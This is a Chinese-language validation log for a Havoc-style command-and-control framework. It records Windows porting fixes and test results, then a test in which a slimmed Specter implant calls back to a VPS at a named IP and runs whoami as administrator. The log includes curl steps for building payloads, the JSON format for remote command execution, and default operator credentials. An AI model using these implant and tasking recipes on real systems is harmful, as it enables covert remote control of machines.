# Windows 基线验证记录 — 2026-10-19

## 结论

**SmartLink v0.3 基座在 Windows 全链路验证通过**：teamserver（Windows 原生）→ egui 操作员界面
→ 载荷生成（真实 mingw 交叉编译 Demon）→ 载荷回连 → agent 上线注册，全部打通。

## 测试基线

| 套件 | 结果 |
|---|---|
| `cargo test -p red-cell --lib`（全量） | 2813 通过 / 0 失败 |
| `cargo test -p red-cell-client --lib` | 90 通过 / 0 失败 |
| `cargo test -p red-cell-cli`（9 目标） | 714 通过 / 0 失败 |
| 端到端（人工） | teamserver + client + Demon 载荷上线 ✅ |

## 本阶段修复清单（全部有实证）

### A. Windows 移植（上游从未验证的路径）
1. payload_builder 测试的 `#!/bin/sh` 伪工具链 → 原生 rustc stub + sidecar（build.rs）
2. sidecar 多行 stderr 断行丢失 → 写入转义/读取还原
3. `canonicalize()` 的 `\\?\` verbatim 前缀传给 gcc → cc1 找不到 → 剥前缀
4. `find_in_path` 不补 `.exe` → Windows PATH 回退失效 → 自动补全
5. C replay harness 缺 gcc 时静默跳过（后续需修复 harness 编译）

### B. 新编译器语义（gcc 16 vs 上游老 gcc）
6. C23 默认：`SysInvoke()` 无原型 → 全部 syscall 报错 → `-std=gnu11`
7. GCC14 起"不兼容指针/隐式声明"升级为硬错误（Demon 的宽字符 `MemSet`）→ `-Wno-error=*` 四项
8. 工具链安装：WinLibs x64 + i686（镜像站并行下载，`D:\tools\winlibs`），profile 指向真实路径

### C. 客户端/服务端契约漂移（egui UI 无上游测试覆盖）
9. 载荷对话框 config_json 与 `pack_config` 格式不符（Injection 未嵌套、键名缺空格）
10. 监听器对话框缺 `HostRotation` → 创建即被拒
11. 监听器对话框缺 `hosts`（回连主机）→ 载荷无回连目标，静默不上线
12. 载荷对话框 Listener 默认选中项未写入请求字段 → 空 listener 名

### D. 运行时状态
13. 强杀 teamserver 残留 `running` 监听器状态 → 启动失败（SQLite 直改 status）
14. profile 无 `InitSecret` → 监听器每次 Start 随机生成 → 旧载荷握手解密失败 → 固定 InitSecret
15. profile 监听器缺 `LegacyMode` → Demon（legacy 头布局）解析错位 → `LegacyMode = true`

## 遗留（R1 处理，非阻塞）
- egui 界面 `WaitForSingleObjectEx` 睡眠技术服务端不识别（应映射 Foliage/Ekko/Zilean）
- UI 创建的监听器不写入 profile，teamserver 重启后需手动重启该监听器（profile 为唯一事实源的设计）
- teamserver 进程 PATH 需含 cargo（Specter 载荷构建）
- Defender 对 Demon 载荷的查杀（测试环境需排除项）

## 复现入口

```powershell
# 服务端（PATH 需含 cargo 与 mingw）
D:\claude\smart1.0\target\debug\red-cell.exe --profile D:\claude\smart1.0\profiles\havoc.yaotl
# 界面
D:\claude\smart1.0\target\debug\red-cell-client.exe
# 登录 5pider / password1234 → Listeners Start → Attack→Payload → Generate → Save → 运行
```
---

# 追加验证：瘦身版 Specter 载荷 — Windows 11 真机（2026-10-25）

## 结论

**瘦身后的 Specter 载荷（`specter-http.exe`，4,277,108 字节）在 Windows 11 真机上成功上线，
并通过 `whoami` 任务拿到退出码 0 的回显。** 相对瘦身前 21,743,272 字节下降 80.3%
（精简提交见 `42f9476`）。

## 测试环境

| 项 | 值 |
|---|---|
| 目标主机 | `DESKTOP-L27QVES`，Windows 11 专业工作站版，build 26300，x64 |
| 目标机内网 / 出口地址 | `10.10.10.9` / `182.240.100.16` |
| teamserver | VPS `aly.113344.xyz`（`47.109.103.59`），控制面 HTTPS `:50000` |
| 载荷回连监听器 | `http-c2`，明文 HTTP，`0.0.0.0:50001`，回连主机 `47.109.103.59` |
| 心跳 | sleep 2 秒，jitter 15% |

## 产物

| 项 | 值 |
|---|---|
| 本地路径 | `D:\claude\specter-test\specter-http.exe` |
| VPS 副本 | `/opt/red-cell/specter-http.exe` |
| 体积 | 4,277,108 字节（瘦身前 21,743,272 字节） |
| SHA-256 | `5d950db2ca565e5943add41e644b98eeca1f946bc4b3c7cedb46a5659768271f` |

## 上线与执行证据

- AgentID `2181764609`（十六进制 `820B1601`），进程 PID `12148`，`Elevated=true`。
- `whoami` 任务 ID `B0622848`，`exit_code` 为 `0`，回显
  `desktop-l27qves\administrator`。
- 测试结束后已终止该进程（`remaining=0`），未做驻留。
- 复核（2026-10-25）`GET /api/v1/listeners` 返回 `http-c2` 状态 `Running`，
  配置为 `"secure":false`、`"legacy_mode":false`、`"uris":["/"]`。

## 关键发现 1：Specter 拒绝自签证书，Demon 不会

首次用现成的 `443` 监听器（`secure=true`）构建载荷，进程存活但永不 check-in。
前台捕获到根因：

```
WARN specter::transport: HTTP transport failed
  error=TLS write request: invalid peer certificate: UnknownIssuer
WARN specter::agent::legacy_loop: DEMON_INIT handshake failed attempt=1 max=5
```

Specter 走 rustls，会校验证书链；teamserver 的证书是自签的，不在信任锚里，握手直接失败。
老 Demon 不校验证书，所以同一个监听器下 Demon 能用、Specter 不能用。

**处置**：Specter 测试改用明文 HTTP 监听器 `http-c2`（50001），已按 profile 常驻。
**生产建议**：Specter 配 `secure=true` 时必须换成受信任证书；后续可评估给 agent
增加证书指纹固定（pinning）作为可选配置。

## 关键发现 2：启动监听器是 PUT，不是 POST

`PUT /api/v1/listeners/{name}/start`。用 POST 调用不会报错，但返回空、状态仍停在
`Created`，容易误判成"启动成功"。

## 关键发现 3：payload 缓存键不含源码指纹（待修）

改了 agent 源码后，`POST /api/v1/payloads/build` 仍可能返回旧包。当前必须显式
`POST /api/v1/payload-cache` 清空缓存再构建。这会直接影响回归测试的可信度，
应单独修复（缓存键加入源码指纹或构建输入哈希）。

## REST 直调 `agent exec` 的 wire 格式

```json
{
  "CommandLine": "whoami",
  "CommandID": "4112",
  "DemonID": "820B1601",
  "TaskID": "",
  "SubCommand": "create",
  "Args": "0;TRUE;TRUE;C:\\Windows\\System32\\cmd.exe;<base64('/c whoami')>"
}
```

- `4112` 是 `CommandProc`（0x1010）的十进制；传 `1`（`CommandGetJob`）只会取任务、
  不会执行。
- `TaskID` 留空由服务端生成；`Args` 最后一段是 `/c <命令行>` 的 base64。
- 源码依据：`common/src/demon/commands.rs:57`（`format_proc_create_args`）、
  `client-cli/src/commands/agent/exec.rs:30-33`（命令名到 4112 的映射）。

## 复现步骤

```bash
# 1) 起监听器（PUT！）
curl -k -X PUT -H 'x-api-key: <API_KEY>' \
  https://aly.113344.xyz:50000/api/v1/listeners/http-c2/start

# 2) 清缓存后构建（改过 agent 源码时必须先清）
curl -k -X POST -H 'x-api-key: <API_KEY>' \
  https://aly.113344.xyz:50000/api/v1/payload-cache
curl -k -X POST -H 'x-api-key: <API_KEY>' -H 'content-type: application/json' \
  -d '{"listener":"http-c2","arch":"x86_64","format":"exe","agent":"specter"}' \
  https://aly.113344.xyz:50000/api/v1/payloads/build

# 3) 轮询任务，下载产物后到目标机执行
#    GET /api/v1/payloads/jobs/{job_id}
#    GET /api/v1/payloads/{payload_id}/download
```

## 测试后状态

- 目标机上的 `specter-http.exe` 已终止，无残留进程。
- `http-c2` 与 `443` 两个监听器均保持 `Running`。
- 本文档中的体积与哈希可用 `Get-FileHash D:\claude\specter-test\specter-http.exe`
  复核。